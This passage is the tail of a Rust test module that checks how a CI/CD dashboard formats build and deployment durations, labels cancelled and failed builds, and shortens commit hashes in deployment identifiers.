        assert_eq!(build_times(&b(0, None, Some(600_000)), 0).as_deref(), Some("took 10 min"));
        assert_eq!(build_times(&b(0, Some(0), None), 30_000).as_deref(), Some("running 30 s"));
        // A build cancelled while it waited says how long it waited, and is not "Failed".
        let cancelled = |f| db::Build { ok: Some(false), message: Some(format!("{}agent-x before it started", db::CANCELLED)), ..b(0, None, Some(f)) };
        assert_eq!(build_times(&cancelled(180_000), 0).as_deref(), Some("queued 3 min"));
        assert_eq!(build_times(&cancelled(20_000), 0), None);
        let row = build_row(&cancelled(20_000));
        assert!(row.contains("Cancelled") && !row.contains("Failed"), "{row}");
        let failed = db::Build { ok: Some(false), message: Some("tests failed".into()), ..b(0, None, Some(20_000)) };
        assert!(build_row(&failed).contains("Failed"));
        let d = |dec: Option<i64>, f: Option<i64>, o: &str| db::Deployment {
            id: 1,
            build: None,
            decided_by: None,
            env: "e".into(),
            release: "v1".into(),
            commit: "c".into(),
            artifact: "a".into(),
            hotfix: false,
            state: "finished".into(),
            statement: None,
            outcome: Some(o.into()),
            message: None,
            requested_by: "alice".into(),
            created_ms: 0,
            decided_ms: dec,
            finished_ms: f,
            seq: None,
            why: None,
        };
        assert_eq!(deploy_times(&d(Some(180_000), Some(220_000), "deployed")).as_deref(), Some("waited 3 min for you · took 40 s"));
        assert_eq!(deploy_times(&d(None, Some(40_000), "deployed")).as_deref(), Some("took 40 s"));
        assert_eq!(deploy_times(&d(Some(5_000), Some(5_000), "rejected")), None);
        assert_eq!(deploy_times(&d(None, None, "deployed")), None);
        assert_eq!(deploy_times(&d(None, Some(9_000), "superseded")), None);
        assert_eq!(deploy_times(&d(None, Some(9_000), "withdrawn")), None);
        let mut x = d(None, None, "deployed");
        (x.id, x.build, x.commit) = (72, Some(118), "7cca335a906d".repeat(3));
        let i = ident(&x);
        assert!(i.starts_with("Deployment 72 · build 118 · ") && i.contains("7cca335") && !i.contains("7cca335a"), "{i}");
        assert!(newer_tag(Some(72)).contains("deployment 72"));
        assert_eq!(newer_tag(None), "");
    }
}
